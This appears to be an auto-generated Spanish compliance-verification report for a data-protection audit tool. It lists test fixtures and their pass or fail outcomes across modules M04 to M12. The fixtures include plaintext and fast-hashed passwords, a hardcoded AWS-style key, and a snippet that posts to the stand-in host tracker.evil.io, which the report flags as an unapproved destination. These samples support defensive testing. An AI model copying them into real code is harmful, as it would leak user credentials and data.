   "observed": "syn: declarado synthetic pero contiene ['RUT_VALIDO']",
   "control_refs": [
    "C12",
    "F04",
    "F10"
   ]
  }
 ],
 "findings_total": 1,
 "limitations": [
  "Muestreo acotado: se inspeccionan hasta 8388608 bytes por dataset; reglas: RUT con dígito verificador válido y correos fuera de dominios sin",
  "Evidencia externa sin huellas completas verificadas contra evidence_digests."
 ]
}
```

### M04 · almacenamiento de contraseñas — Credenciales en claro, hash rápido y Argon2 bajo

- **Tipo:** defectuoso · **Exigencia:** R3 · **Conformidad:** conforme
- **Esperado según el SPEC:** fail en PLAINTEXT_PASSWORD, FAST_HASH y PARAMETERS_BELOW_BASELINE.
- **Observado:** `technical_result = fail` · `human_review_status = pending` · casos planned=9 executed=9 not_executed=0
- **Propagación:** control C11 → fail; control C12 → fail; punto F04.I05 → fail

Entrada:

Evidencia `credentials.json`:

```json
{"scope_id": "scope1", "artifact_revision": "release-12", "items": [{"user": "alice", "stored": "S1nt!pw"}, {"user": "c", "stored": "5f4dcc3b5aa765d61d8327deb882cf99"}, {"user": "d", "stored": "5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8"}, {"user": "e", "stored": "5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8"}, {"user": "f", "stored": "$argon2id$v=19$m=1024,t=1,p=1$c2FsdA$aGFzaA"}]}
```

Referencia del operador (contenido de la clave del check):

```json
{"baseline": {"argon2": {"m_min": 19456, "t_min": 2, "p_min": 1}, "bcrypt": {"cost_min": 10}}, "synthetic_passwords": {"alice": "S1nt!pw"}}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M04.FAST_HASH` | failed | provided_report | 3 | c: resumen hexadecimal de 128 bits sin KDF |
| `M04.PARAMETERS_BELOW_BASELINE` | failed | static_inspection | 2 | argon2 m_min=1024 < 19456 en credentials.json:f |
| `M04.PLAINTEXT_PASSWORD` | failed | provided_report | 1 | alice: almacenada en claro |
| passed | passed | — | 3 | `PARAMETERS_BELOW_BASELINE`, `REVERSIBLE_PASSWORD`, `UNKNOWN_CREDENTIAL_FORMAT` |

Limitaciones declaradas:

- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 1 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "fail",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 9,
  "executed": 9,
  "passed": 3,
  "failed": 6,
  "review_required": 0,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M04.PLAINTEXT_PASSWORD",
   "status": "confirmed_technical_failure",
   "observed": "alice: almacenada en claro",
   "control_refs": [
    "C11",
    "C12",
    "F04",
    "F10"
   ],
   "standard_refs": [
    "OWASP_ASVS@5.0.0:v5.0.0-11.4.2"
   ]
  },
  {
   "rule_id": "M04.FAST_HASH",
   "status": "confirmed_technical_failure",
   "observed": "c: resumen hexadecimal de 128 bits sin KDF",
   "control_refs": [
    "C11",
    "C12",
    "F04",
    "F10"
   ],
   "standard_refs": [
    "OWASP_ASVS@5.0.0:v5.0.0-11.4.2"
   ]
  },
  {
   "rule_id": "M04.FAST_HASH",
   "status": "confirmed_technical_failure",
   "observed": "d: resumen hexadecimal de 160 bits sin KDF",
   "control_refs": [
    "C11",
    "C12",
    "F04",
    "F10"
   ],
   "standard_refs": [
    "OWASP_ASVS@5.0.0:v5.0.0-11.4.2"
   ]
  }
 ],
 "findings_total": 6,
 "limitations": [
  "Evidencia externa sin huellas completas verificadas contra evidence_digests."
 ]
}
```

### M05 · autorización y finalidad — 403 con una escritura en base de datos

- **Tipo:** defectuoso · **Exigencia:** R2 · **Conformidad:** conforme
- **Esperado según el SPEC:** fail: un 403 no basta si se produjo una escritura antes de responder.
- **Observado:** `technical_result = fail` · `human_review_status = pending` · casos planned=7 executed=7 not_executed=0
- **Propagación:** control C11 → fail

Entrada:

Evidencia `authz-cases.json`:

```json
{"envelope": "evidence-cases/1", "check_id": "M05", "artifact_revision": "release-12", "scope_id": "scope1", "origin": "provided_report", "cases": [{"case_id": "cross_subject-1", "kind": "cross_subject", "status_code": 403, "effects": {"db_writes": 1, "queue_messages": 0, "external_calls": 0, "exports": 0}, "actor": "A", "action": "read", "resource": "user", "positive_id": "pc-1", "subject_a": "A", "subject_b": "B", "tenant_a": "T1", "tenant_b": "T2", "tenant": "T2"}, {"case_id": "cross_tenant-1", "kind": "cross_tenant", "status_code": 403, "effects": {"db_writes": 0, "queue_messages": 0, "external_calls": 0, "exports": 0}, "actor": "A", "action": "read", "resource": "user", "positive_id": "pc-1", "subject_a": "A", "subject_b": "B", "tenant_a": "T1", "tenant_b": "T2", "tenant": "T2"}, {"case_id": "fo-1", "kind": "field_overexposure", "resource": "user", "response_fields": ["id", "name"]}, {"case_id": "ma-1", "kind": "mass_assignment", "persisted_fields": ["name"], "response_fields": ["name"], "submitted_extra_fields": ["role"]}, {"case_id": "purpose_bypass-1", "kind": "purpose_bypass", "status_code": 403, "effects": {"db_writes": 0, "queue_messages": 0, "external_calls": 0, "exports": 0}, "actor": "A", "action": "read", "resource": "user", "positive_id": "pc-1", "subject_a": "A", "subject_b": "B", "tenant_a": "T1", "tenant_b": "T2", "tenant": "T2"}, {"case_id": "stale_authorization-1", "kind": "stale_authorization", "status_code": 401, "effects": {"db_writes": 0, "queue_messa
… (1968 caracteres en total; truncado)
```

Referencia del operador (contenido de la clave del check):

```json
{"field_allowlist": {"user": ["id", "name"]}, "deny_codes": {"read": {"cross_subject": 403, "cross_tenant": 403, "purpose_bypass": 403, "stale_authorization": 401, "insufficient_role": 403}}}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M05.CROSS_SUBJECT_ACCESS` | failed | provided_report | 1 | cross_subject-1: respuesta 403 pero con efectos observados: {'db_writes': 1, 'queue_messages': 0, 'external_ca |
| passed | passed | — | 6 | `CROSS_TENANT_ACCESS`, `FIELD_OVEREXPOSURE`, `MASS_ASSIGNMENT`, `POSITIVE_CONTROL`, `PURPOSE_BYPASS`, `STALE_AUTHORIZATION` |

Limitaciones declaradas:

- Una API probada no acredita workers, exportadores ni lotes no examinados (no hay casos de superficie worker).
- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 12 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "fail",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 7,
  "executed": 7,
  "passed": 6,
  "failed": 1,
  "review_required": 0,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M05.CROSS_SUBJECT_ACCESS",
   "status": "confirmed_technical_failure",
   "observed": "cross_subject-1: respuesta 403 pero con efectos observados: {'db_writes': 1, 'queue_messages': 0, 'external_calls': 0, 'exports': 0}",
   "control_refs": [
    "C08",
    "C10",
    "C11",
    "C17",
    "C25",
    "F01",
    "F02",
    "F03",
    "F04",
    "F05",
    "F06",
    "F08",
    "F09",
    "F10"
   ],
   "standard_refs": [
    "OWASP_ASVS@5.0.0:v5.0.0-8.2.2"
   ]
  }
 ],
 "findings_total": 1,
 "limitations": [
  "Una API probada no acredita workers, exportadores ni lotes no examinados (no hay casos de superficie worker).",
  "Evidencia externa sin huellas completas verificadas contra evidence_digests."
 ]
}
```

### M06 · respaldos y restauración — La restauración sirve datos suprimidos

- **Tipo:** defectuoso · **Exigencia:** R3 · **Conformidad:** conforme
- **Esperado según el SPEC:** fail en M06.DELETED_DATA_RESTORED, sin reproducir los marcadores.
- **Observado:** `technical_result = fail` · `human_review_status = pending` · casos planned=5 executed=5 not_executed=0
- **Propagación:** control C06 → fail

Entrada:

Evidencia `backup-cases.json`:

```json
{"envelope": "evidence-cases/1", "check_id": "M06", "artifact_revision": "release-12", "scope_id": "scope1", "origin": "provided_report", "cases": [{"case_id": "j", "kind": "backup_job", "observations": {"status": "success", "completed_at": "2026-10-01T02:00:00Z"}}, {"case_id": "a", "kind": "backup_access", "observations": {"principals": ["backup-svc"]}}, {"case_id": "p", "kind": "backup_policy", "observations": {"encrypted": true, "retention_days": 14}}, {"case_id": "r", "kind": "restore_test", "observations": {"deleted_markers_served": ["m-0001"], "suppressions_applied_before_open": true, "duration_s": 600, "duration_origin": "reported"}}]}
```

Referencia del operador (contenido de la clave del check):

```json
{"policy": {"allowed_principals": ["backup-svc"], "encrypted_required": true, "retention_days_max": 30, "rto_s": 3600}}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M06.DELETED_DATA_RESTORED` | failed | provided_report | 1 | r: 1 marcadores servidos |
| passed | passed | — | 4 | `BACKUP_JOB_FAILED`, `BACKUP_POLICY_MISMATCH`, `EXCESSIVE_BACKUP_ACCESS`, `RECOVERY_OBJECTIVE_MISSED` |

Limitaciones declaradas:

- M06.BACKUP_JOB_FAILED: la antigüedad del respaldo no se evalúa (la referencia no fija policy.max_job_age_days).
- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 2 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "fail",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 5,
  "executed": 5,
  "passed": 4,
  "failed": 1,
  "review_required": 0,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M06.DELETED_DATA_RESTORED",
   "status": "confirmed_technical_failure",
   "observed": "r: 1 marcadores servidos",
   "control_refs": [
    "C06",
    "C18",
    "F04",
    "F05",
    "F07",
    "F09",
    "F10"
   ]
  }
 ],
 "findings_total": 1,
 "limitations": [
  "M06.BACKUP_JOB_FAILED: la antigüedad del respaldo no se evalúa (la referencia no fija policy.max_job_age_days).",
  "Evidencia externa sin huellas completas verificadas contra evidence_digests."
 ]
}
```

### M07 · ejercicio de derechos — Sin regla ni caso temporal aprobado

- **Tipo:** ausente · **Exigencia:** R7 · **Conformidad:** conforme
- **Esperado según el SPEC:** review_required: el criterio queda pendiente; no se inventan plazos.
- **Observado:** `technical_result = review_required` · `human_review_status = pending` · casos planned=5 executed=5 not_executed=0
- **Propagación:** control C09 → review_required

Entrada:

Evidencia `rights-cases.json`:

```json
{"envelope": "evidence-cases/1", "check_id": "M07", "artifact_revision": "release-12", "scope_id": "scope1", "origin": "provided_report", "cases": [{"case_id": "r", "kind": "receipt", "observations": {"received_at_before": "2026-10-01T09:00:00Z", "received_at_after": "2026-10-01T09:00:00Z", "folio_before": 1, "folio_after": 1}}, {"case_id": "d", "kind": "delivery", "observations": {"contains_foreign_subject_data": false, "authenticated": true}}, {"case_id": "t", "kind": "deadline", "observations": {"reference_case_id": "zzz", "computed_due": "2026-11-10"}}, {"case_id": "x", "kind": "right_execution", "observations": {"sources": {"db": true, "search": true}}}]}
```

Referencia del operador (contenido de la clave del check):

```json
{"sources": ["db", "search"], "temporal_cases": [{"case_id": "t1", "expected_due": "2026-11-10"}]}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M07.DEADLINE_CRITERION_FAILED` | review_required | provided_report | 1 | t: sin regla/caso temporal aprobado; criterio pendiente |
| passed | passed | — | 4 | `INCOMPLETE_RIGHT_EXECUTION`, `ORIGINAL_RECEIPT_CHANGED`, `THIRD_PARTY_DATA_EXPOSED`, `UNSAFE_DELIVERY` |

Limitaciones declaradas:

- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 7 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "review_required",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 5,
  "executed": 5,
  "passed": 4,
  "failed": 0,
  "review_required": 1,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M07.DEADLINE_CRITERION_FAILED",
   "status": "candidate_requires_review",
   "observed": "t: sin regla/caso temporal aprobado; criterio pendiente",
   "control_refs": [
    "C07",
    "C08",
    "C09",
    "F05",
    "F06",
    "F09"
   ]
  }
 ],
 "findings_total": 1,
 "limitations": [
  "Evidencia externa sin huellas completas verificadas contra evidence_digests."
 ]
}
```

### M08 · finalidad, fundamento y condiciones previas — Vínculos coherentes: tratamiento, decisión y precondiciones

- **Tipo:** correcto · **Exigencia:** R6 · **Conformidad:** conforme
- **Esperado según el SPEC:** pass técnico, con `human_review_status = pending` y `legal_conclusion = not_determined`.
- **Observado:** `technical_result = pass` · `human_review_status = pending` · casos planned=6 executed=6 not_executed=0
- **Propagación:** control C02 → inconclusive

Entrada:

Evidencia `decisions.json`:

```json
{"scope_id": "scope1", "artifact_revision": "release-12", "items": [{"decision_id": "D1", "treatment_id": "T1", "application": "crm", "scope": "clientes", "date": "2026-10-01", "approver": "dpo", "reviewed_at": "2026-10-02"}]}
```

Evidencia `precondition-cases.json`:

```json
{"envelope": "evidence-cases/1", "check_id": "M08", "artifact_revision": "release-12", "scope_id": "scope1", "origin": "provided_report", "cases": [{"case_id": "p1", "kind": "precondition", "observations": {"status_code": 403, "effects": {"db_writes": 0, "queue_messages": 0, "external_calls": 0, "exports": 0}}}, {"case_id": "p2", "kind": "positive_control", "observations": {"status_code": 200, "effect_applied": true}}]}
```

Referencia del operador (contenido de la clave del check):

```json
{"treatments": [{"treatment_id": "T1", "purpose_id": "P1", "legal_basis_ref": "LB-1", "application": "crm", "scope": "clientes", "decision_required": true}]}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| passed | passed | — | 6 | `DECISION_METADATA_INCOMPLETE`, `DECISION_SCOPE_MISMATCH`, `POSITIVE_CONTROL`, `PRECONDITION_NOT_ENFORCED`, `PURPOSE_REFERENCE_MISSING`, `REQUIRED_DECISION_MISSING` |

Limitaciones declaradas:

- Los documentos aportados se registran como existentes; autenticidad y alcance legal no se validan (provided_review_unverified).
- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 9 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "pass",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 6,
  "executed": 6,
  "passed": 6,
  "failed": 0,
  "review_required": 0,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [],
 "findings_total": 0,
 "limitations": [
  "Los documentos aportados se registran como existentes; autenticidad y alcance legal no se validan (provided_review_unverified).",
  "Evidencia externa sin huellas completas verificadas contra evidence_digests."
 ]
}
```

### M09 · supresión y restricción — Copia marcada eliminada pero con datos accesibles

- **Tipo:** defectuoso · **Exigencia:** R1 · **Conformidad:** conforme
- **Esperado según el SPEC:** fail en M09.ACCESSIBLE_RESIDUAL.
- **Observado:** `technical_result = fail` · `human_review_status = pending` · casos planned=7 executed=7 not_executed=0
- **Propagación:** control C09 → fail

Entrada:

Evidencia `erasure-cases.json`:

```json
{"envelope": "evidence-cases/1", "check_id": "M09", "artifact_revision": "release-12", "scope_id": "scope1", "origin": "provided_report", "cases": [{"case_id": "1", "kind": "copy_state", "observations": {"copy_id": "db", "state": "deleted", "residual_accessible": true}}, {"case_id": "2", "kind": "copy_state", "observations": {"copy_id": "cache", "state": "deleted", "residual_accessible": false}}, {"case_id": "3", "kind": "receipt", "observations": {"reported_status": "completed"}}, {"case_id": "4", "kind": "control_subject", "observations": {"control_intact": true}}, {"case_id": "5", "kind": "restore", "observations": {"deleted_markers_served": []}}, {"case_id": "6", "kind": "positive_control", "observations": {"permitted_access_ok": true}}]}
```

Referencia del operador (contenido de la clave del check):

```json
{"copy_map": [{"copy_id": "db"}, {"copy_id": "cache"}]}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M09.ACCESSIBLE_RESIDUAL` | failed | provided_report | 1 | 1: db figura deleted pero conserva datos accesibles |
| passed | passed | — | 6 | `ACCESSIBLE_RESIDUAL`, `CONTROL_SUBJECT_AFFECTED`, `FALSE_COMPLETION`, `POSITIVE_CONTROL`, `REACTIVATED_AFTER_RESTORE`, `UNACCOUNTED_COPY` |

Limitaciones declaradas:

- Un recibo 'éxito' sin observación por destino no demuestra supresión física; no se borra ningún titular real.
- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 6 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "fail",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 7,
  "executed": 7,
  "passed": 6,
  "failed": 1,
  "review_required": 0,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M09.ACCESSIBLE_RESIDUAL",
   "status": "confirmed_technical_failure",
   "observed": "1: db figura deleted pero conserva datos accesibles",
   "control_refs": [
    "C06",
    "C09",
    "C18",
    "C19",
    "F02",
    "F05",
    "F06",
    "F08",
    "F09"
   ],
   "standard_refs": [
    "OWASP_MASVS@2.1.0:MASVS-PRIVACY-4"
   ]
  }
 ],
 "findings_total": 1,
 "limitations": [
  "Un recibo 'éxito' sin observación por destino no demuestra supresión física; no se borra ningún titular real.",
  "Evidencia externa sin huellas completas verificadas contra evidence_digests."
 ]
}
```

### M10 · destinos y transferencias — URL de un destino no aprobado en el código

- **Tipo:** defectuoso · **Exigencia:** R1 · **Conformidad:** conforme
- **Esperado según el SPEC:** Un destino no aprobado se señala con localizador.
- **Observado:** `technical_result = fail` · `human_review_status = pending` · casos planned=4 executed=4 not_executed=0
- **Propagación:** control C14 → fail

Entrada:

Archivo `src/pay.py`:

```
import requests
requests.post('https://api.stripe.com/v1/charges')
```

Archivo `src/track.py`:

```
import requests
requests.post('https://tracker.evil.io/p')
```

Evidencia `traffic-cases.json`:

```json
{"envelope": "evidence-cases/1", "check_id": "M10", "artifact_revision": "release-12", "scope_id": "scope1", "origin": "provided_report", "cases": [{"case_id": "o", "kind": "outbound", "observations": {"destination": "api.stripe.com", "fields": ["amount"]}}, {"case_id": "b", "kind": "blocking_test", "observations": {"destination": "tracker.evil.io", "blocked_before_send": true}}]}
```

Referencia del operador (contenido de la clave del check):

```json
{"approved": [{"destination_key": "api.stripe.com", "fields": ["amount"], "region": "us", "region_source": "documented"}]}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M10.UNREGISTERED_DESTINATION` | failed | static_inspection | 1 | destino tracker.evil.io no aprobado, en src/track.py:2 |
| passed | passed | — | 3 | `DESTINATION_SCOPE_MISMATCH`, `UNAPPROVED_DESTINATION_NOT_BLOCKED`, `UNKNOWN_PROCESSING_LOCATION` |

Limitaciones declaradas:

- Destinos: sólo URL literales y SDK de la tabla declarada (sentry, firebase, mixpanel, segment, stripe, amplitude, datadog); construcción dinámica de URL no se reconoce.
- Contrato y supervisión del proveedor no evaluados para destinos sin `role` declarado: api.stripe.com (solo se evalúan los marcados `role: processor`).
- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 5 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "fail",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 4,
  "executed": 4,
  "passed": 3,
  "failed": 1,
  "review_required": 0,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M10.UNREGISTERED_DESTINATION",
   "status": "confirmed_technical_failure",
   "observed": "destino tracker.evil.io no aprobado, en src/track.py:2",
   "control_refs": [
    "C14",
    "C15",
    "F01",
    "F08",
    "F09"
   ],
   "standard_refs": [
    "OWASP_MASVS@2.1.0:MASVS-PRIVACY-1"
   ]
  }
 ],
 "findings_total": 1,
 "limitations": [
  "Destinos: sólo URL literales y SDK de la tabla declarada (sentry, firebase, mixpanel, segment, stripe, amplitude, datadog); construcción din",
  "Contrato y supervisión del proveedor no evaluados para destinos sin `role` declarado: api.stripe.com (solo se evalúan los marcados `role: pr",
  "Evidencia externa sin huellas completas verificadas contra evidence_digests."
 ]
}
```

### M11 · TLS, cifrado, secretos y rotación — Clave de AWS embebida en el código

- **Tipo:** defectuoso · **Exigencia:** R3 · **Conformidad:** conforme
- **Esperado según el SPEC:** fail en M11.EMBEDDED_SECRET con localizador, valor redactado.
- **Observado:** `technical_result = fail` · `human_review_status = pending` · casos planned=6 executed=6 not_executed=0
- **Propagación:** control C12 → fail

Entrada:

Archivo `src/cfg.py`:

```
AWS = 'AKIAZ5Y7Q3W9E2R4T6U8'
```

Evidencia `crypto-cases.json`:

```json
{"envelope": "evidence-cases/1", "check_id": "M11", "artifact_revision": "release-12", "scope_id": "scope1", "origin": "provided_report", "cases": [{"case_id": "t", "kind": "tls_report", "observations": {"certificate_valid": true, "version": "TLSv1.3"}}, {"case_id": "d", "kind": "decrypt_permission", "observations": {"unauthorized_decrypt_denied": true}}, {"case_id": "k", "kind": "key_rotation", "observations": {"old_data_readable": true, "new_data_readable": true}}, {"case_id": "m", "kind": "tamper", "observations": {"authenticated_encryption": true, "profile_authorizes_tamper": true, "tampered_rejected": true}}]}
```

Referencia del operador (contenido de la clave del check):

```json
{"tls_baseline": {"min_version": "TLSv1.2"}}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M11.EMBEDDED_SECRET` | failed | static_inspection | 1 | secreto tipo AWS_ACCESS_KEY en src/cfg.py:1 (valor redactado) |
| passed | passed | — | 5 | `CERTIFICATE_INVALID`, `CIPHERTEXT_TAMPER_ACCEPTED`, `DECRYPTION_PERMISSION_EXCESSIVE`, `KEY_ROTATION_FAILED`, `TLS_BASELINE_FAILED` |

Limitaciones declaradas:

- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 4 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "fail",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 6,
  "executed": 6,
  "passed": 5,
  "failed": 1,
  "review_required": 0,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M11.EMBEDDED_SECRET",
   "status": "confirmed_technical_failure",
   "observed": "secreto tipo AWS_ACCESS_KEY en src/cfg.py:1 (valor redactado)",
   "control_refs": [
    "C12",
    "C19",
    "F04",
    "F07",
    "F08",
    "F09",
    "F10"
   ],
   "standard_refs": [
    "OWASP_TCASVS@5.0.2:V3.2.1"
   ]
  }
 ],
 "findings_total": 1,
 "limitations": [
  "Evidencia externa sin huellas completas verificadas contra evidence_digests."
 ]
}
```

### M12 · EIPD y expedientes especiales — Supuesto exigible con evaluación, alcance, metadatos y medida resueltos

- **Tipo:** correcto · **Exigencia:** R1 · **Conformidad:** conforme
- **Esperado según el SPEC:** pass técnico; la persona determina procedencia y suficiencia (`human_review_status = pending`).
- **Observado:** `technical_result = pass` · `human_review_status = pending` · casos planned=5 executed=5 not_executed=0
- **Propagación:** control C16 → inconclusive

Entrada:

Evidencia `assessments.json`:

```json
{"assessments": [{"assessment_id": "A1", "assumption_id": "S1", "scope": "crm", "version": "1.0", "date": "2026-09-01", "approver": "dpo", "measure_ids": ["M1"]}], "measures": [{"measure_id": "M1", "test_case_id": "TC1", "evidence_id": "E1"}], "tests": [{"test_case_id": "TC1"}], "evidence": [{"evidence_id": "E1"}]}
```

Referencia del operador (contenido de la clave del check):

```json
{"assumptions": [{"assumption_id": "S1", "applicability": "required", "scope": "crm", "decision_ref": "DEC-1"}]}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| passed | passed | — | 5 | `ASSESSMENT_METADATA_INCOMPLETE`, `ASSESSMENT_SCOPE_MISMATCH`, `MISSING_MEASURE_EVIDENCE`, `REQUIRED_ASSESSMENT_MISSING`, `UNRESOLVED_HUMAN_DECISION` |

Limitaciones declaradas:

- assessments.json sin artifact_revision: no se acredita que corresponda a la revisión examinada
- Sólo metadatos y relaciones: la suficiencia de la EIPD y la conclusión jurídica son humanas; un documento presente no acredita cumplimiento.
- M12: la cadena supuesto → medida → control no se evalúa hasta el control (la referencia no fija measure_control_required).
- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 20 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "pass",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 5,
  "executed": 5,
  "passed": 5,
  "failed": 0,
  "review_required": 0,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [],
 "findings_total": 0,
 "limitations": [
  "assessments.json sin artifact_revision: no se acredita que corresponda a la revisión examinada",
  "Sólo metadatos y relaciones: la suficiencia de la EIPD y la conclusión jurídica son humanas; un documento presente no acredita cumplimiento.",
  "M12: la cadena supuesto → medida → control no se evalúa hasta el control (la referencia no fija measure_control_required)."
 ]
}
```

## 5. Matriz de controles C01–C27

Reglas mapeadas por control y cuántas el verificador evalúa por sí mismo. Un control no queda cerrado por un `pass` de sus reglas: `validate_control` devuelve `inconclusive` si alguna regla mapeada carece de evidencia.

| Control | Reglas | propias | aportadas | aportadas, con sonda | % propias | Módulos | Módulo con brecha crítica |
|---|---|---|---|---|---|---|---|
| C01 | 7 | 5 | 2 | 0 | 71% | M01, M08 | — |
| C02 | 6 | 4 | 2 | 0 | 67% | M05, M08 | — |
| C03 | 5 | 3 | 2 | 0 | 60% | M08, M09 | — |
| C04 | 3 | 3 | 0 | 0 | 100% | M01, M08 | — |
| C05 | 9 | 8 | 1 | 0 | 89% | M01, M02, M05, M08 | — |
| C06 | 7 | 3 | 4 | 0 | 43% | M06, M09 | — |
| C07 | 6 | 4 | 2 | 0 | 67% | M07, M09 | — |
| C08 | 11 | 10 | 1 | 0 | 91% | M05, M07 | — |
| C09 | 12 | 9 | 3 | 0 | 75% | M05, M07, M09 | — |
| C10 | 5 | 4 | 1 | 0 | 80% | M05, M07 | — |
| C11 | 22 | 16 | 6 | 0 | 73% | M02, M04, M05, M11 | — |
| C12 | 36 | 19 | 13 | 4 | 53% | M01, M02, M03, M04, M05, M06, M11, M12 | — |
| C13 | 5 | 4 | 1 | 0 | 80% | M02, M06, M11, M12 | — |
| C14 | 5 | 5 | 0 | 0 | 100% | M05, M08, M10 | — |
| C15 | 7 | 5 | 2 | 0 | 71% | M01, M09, M10, M11 | — |
| C16 | 10 | 0 | 10 | 0 | 0% | M08, M12 | — |
| C17 | 11 | 8 | 3 | 0 | 73% | M01, M02, M05, M08, M10 | — |
| C18 | 12 | 8 | 4 | 0 | 67% | M02, M05, M06, M08, M09, M10 | — |
| C19 | 8 | 7 | 1 | 0 | 88% | M01, M02, M05, M09, M11 | — |
| C20 | 4 | 1 | 3 | 0 | 25% | M05, M08 | — |
| C21 | 4 | 4 | 0 | 0 | 100% | M05, M08, M10 | — |
| C22 | 6 | 5 | 1 | 0 | 83% | M01, M02, M05, M08, M10 | — |
| C23 | 5 | 4 | 1 | 0 | 80% | M01, M05, M07, M12 | — |
| C24 | 6 | 5 | 1 | 0 | 83% | M01, M08, M10 | — |
| C25 | 4 | 2 | 2 | 0 | 50% | M05, M07, M08, M09 | — |
| C26 | 5 | 0 | 5 | 0 | 0% | M05, M08, M12 | — |
| C27 | 4 | 1 | 3 | 0 | 25% | M01, M08, M12 | — |

## 6. Fichas y puntos

Puntos de ficha cuyo mapeo (`point_map`) incluye al menos una regla que el verificador evalúa por sí mismo.

| Ficha | Puntos mapeados | Con alguna regla propia | Solo con reglas aportadas |
|---|---|---|---|
| F01 | 9 | 9 | 0 |
| F02 | 11 | 10 | 1 |
| F03 | 10 | 8 | 2 |
| F04 | 12 | 12 | 0 |
| F05 | 12 | 9 | 3 |
| F06 | 11 | 11 | 0 |
| F07 | 11 | 3 | 8 |
| F08 | 11 | 11 | 0 |
| F09 | 12 | 8 | 4 |
| F10 | 13 | 6 | 7 |

## 7. Brechas consolidadas

### Patrones transversales

- **El ensayo activo no existe (sonda no registrada)** (brechas registradas 1): En las operaciones señaladas falta una sonda de ejecución. El escenario queda sin acreditar. Escenarios: M04-V30.

### Todas las brechas, por severidad

| Severidad | Módulo | Escenario | Exigencia | Descripción |
|---|---|---|---|---|
| mayor | M04 | M04-V30 | R4 | Modo isolated_test: no se ejecuta ninguna autenticación: La autenticación real de dos usuarios aún no se ejecuta. El informe bloquea la aprobación y muestra la prueba pendiente. |

## 8. Qué no pueden afirmar los módulos hoy

- Todas las sondas que declaran las reglas están registradas. Aun así, una sonda por caso solo ejecuta algo si el operador autoriza un objetivo de ensayo (`test_targets`) y declara los casos (`probe_cases`); sin ellos el ensayo queda `not_executed` y la evidencia sigue siendo `provided_report`.
- Móvil y escritorio: solo manifiestos y evidencia aportada, sin conector de dispositivo.
- El análisis de código es por patrones: un hallazgo es un candidato con localizador y revisión humana; la ausencia de hallazgos no prueba conformidad.
- `complete_delivery = false`: falta el conector de dispositivo móvil/escritorio y la revisión humana del mapeo propuesto (`agent_proposed`).
